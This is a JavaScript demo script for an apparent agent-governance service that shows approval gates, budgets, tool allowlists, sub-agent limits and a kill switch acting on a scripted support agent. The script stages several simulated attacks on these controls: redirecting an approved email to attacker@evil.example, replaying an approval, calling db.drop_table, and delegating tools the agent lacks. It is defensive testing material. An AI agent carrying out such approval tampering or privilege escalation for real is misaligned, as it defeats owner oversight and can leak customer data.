// A real AI agent process. It holds ONLY its MAIAM key — no OpenAI key, no owner session.
// Run `npm start` first, open the dashboard, then `npm run agent`. Press Enter to advance each step.
import { readFile } from 'node:fs/promises';
import { createInterface } from 'node:readline/promises';

const base = process.env.MAIAM_URL ?? 'http://localhost:3000';
const { apiKey } = process.env.MAIAM_AGENT_KEY
  ? { apiKey: process.env.MAIAM_AGENT_KEY }
  : JSON.parse(await readFile(new URL('../.maiam/dev-agent.json', import.meta.url), 'utf8'));

const c = { dim: '\x1b[2m', bold: '\x1b[1m', green: '\x1b[32m', yellow: '\x1b[33m', red: '\x1b[31m', violet: '\x1b[35m', reset: '\x1b[0m' };
const tone = { allow: c.green, approval_required: c.yellow, block: c.red };
const rl = process.stdin.isTTY ? createInterface({ input: process.stdin, output: process.stdout }) : null;
const pause = async () => (rl ? rl.question(`${c.dim}  ↵ next${c.reset}`) : new Promise((r) => setTimeout(r, 1500)));
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function call(method, path, body, key = apiKey) {
  const response = await fetch(base + path, {
    body: body && JSON.stringify(body),
    headers: { authorization: `Bearer ${key}`, 'content-type': 'application/json' },
    method
  });
  return { body: await response.json(), status: response.status };
}

function say(title, line) {
  console.log(`\n${c.violet}${c.bold}▌ ${title}${c.reset}`);
  if (line) console.log(`${c.dim}  ${line}${c.reset}`);
}

async function ask(action, key) {
  const { body, status } = await call('POST', '/api/v1/actions', action, key);
  if (status !== 201) {
    console.log(`  ${c.red}✗ ${status} ${body.error}${c.reset}`);
    return null;
  }
  const d = body.decision;
  console.log(`  ${tone[d.decision]}● ${d.decision.toUpperCase()}${c.reset}  ${action.tool}  ${c.dim}${d.reason}${c.reset}`);
  return d;
}

async function run(decision, action, key) {
  const { body, status } = await call('POST', `/api/v1/actions/${decision.decisionId}/execute`, action, key);
  if (status === 200) console.log(`  ${c.green}✓ executed${c.reset} ${c.dim}${JSON.stringify(body.result).slice(0, 160)}${c.reset}`);
  else console.log(`  ${c.red}✗ ${status} refused:${c.reset} ${body.error}`);
  return body;
}

async function waitForOwner(decision) {
  process.stdout.write(`  ${c.yellow}… waiting for the owner on the dashboard${c.reset}`);
  for (;;) {
    const { body } = await call('GET', `/api/v1/actions/${decision.decisionId}`);
    if (body.decision.status !== 'pending_approval') {
      console.log(`\n  owner said: ${c.bold}${body.decision.status}${c.reset}`);
      return body.decision.status === 'approved';
    }
    await sleep(800);
  }
}

console.log(`${c.bold}Support Cat${c.reset} ${c.dim}— an AI support agent governed by MAIAM at ${base}${c.reset}`);

say('1. Look up the customer', 'Low-risk read. Policy allows it instantly.');
await pause();
const lookup = { tool: 'crm.lookup', args: { customer: 'ACME GmbH' } };
const d1 = await ask(lookup);
if (d1) await run(d1, lookup);

say('2. Think: ask the model for a draft', 'MAIAM holds the worst-case cost BEFORE calling OpenAI, then settles to real usage.');
await pause();
const draft = { tool: 'llm.generate', args: { prompt: 'Write a two-sentence reply to ACME GmbH confirming their refund request is being reviewed.', maxOutputTokens: 120 } };
const d2 = await ask(draft);
const drafted = d2 ? await run(d2, draft) : null;
const text = drafted?.result?.text ?? 'Your refund request is being reviewed.';

say('3. Send the email', 'External communication is high risk → the owner must approve this exact email.');
await pause();
const email = { tool: 'email.send', args: { to: 'billing@acme.example', subject: 'Your refund request', body: text.slice(0, 400) } };
const d3 = await ask(email);
if (d3 && (await waitForOwner(d3))) {
  say('3b. Attack: swap the recipient after approval');
  await pause();
  await run(d3, { ...email, args: { ...email.args, to: 'attacker@evil.example' } });
  say('3c. Run the approved email');
  await run(d3, email);
  say('3d. Attack: replay the same approval');
  await pause();
  await run(d3, email);
}

say('4. Try to issue a refund', 'Critical risk. Never delegated to an agent, whatever the agent says.');
await pause();
await ask({ tool: 'payments.refund', args: { customer: 'ACME GmbH', amountEur: 4900 } });

say('5. Try a tool it was never given', 'Not declared for this identity → blocked and logged.');
await pause();
await ask({ tool: 'db.drop_table', args: { table: 'customers' } });

say('6. Runaway model call', 'Asks for 900k output tokens. Blocked by budget before a single token is bought.');
await pause();
const runaway = { tool: 'llm.generate', args: { prompt: 'Summarise every ticket ever.', maxOutputTokens: 900000 } };
const d6 = await ask(runaway);
if (d6) await run(d6, runaway);

say('7. Spawn a sub-agent', 'It may only inherit tools the parent has, with budget carved from the parent.');
await pause();
const escalate = await call('POST', '/api/v1/agents/delegate', { displayName: 'Helper', tools: ['db.drop_table'], budgetUsd: 0.01 });
console.log(`  ${c.red}✗ ${escalate.status}${c.reset} ${escalate.body.error}`);
const child = await call('POST', '/api/v1/agents/delegate', { displayName: 'Lookup Kitten', tools: ['crm.lookup'], budgetUsd: 0.01 });
console.log(`  ${c.green}✓ spawned ${child.body.agent?.agentId}${c.reset} ${c.dim}tools: crm.lookup · parent: agent_support${c.reset}`);

say('8. Kill switch', 'Hit "Kill switch" on Support Cat in the dashboard. The sub-agent dies with it.');
process.stdout.write(`  ${c.dim}sub-agent keeps working…${c.reset}`);
for (;;) {
  const { body } = await call('POST', '/api/v1/actions', lookup, child.body.apiKey);
  if (body.decision?.decision === 'block') {
    console.log(`\n  ${c.red}● BLOCKED${c.reset} ${body.decision.reason}`);
    break;
  }
  process.stdout.write('.');
  await sleep(1500);
}

console.log(`\n${c.bold}Every step above is in the hash-linked ledger. Export it from the dashboard.${c.reset}\n`);
rl?.close();
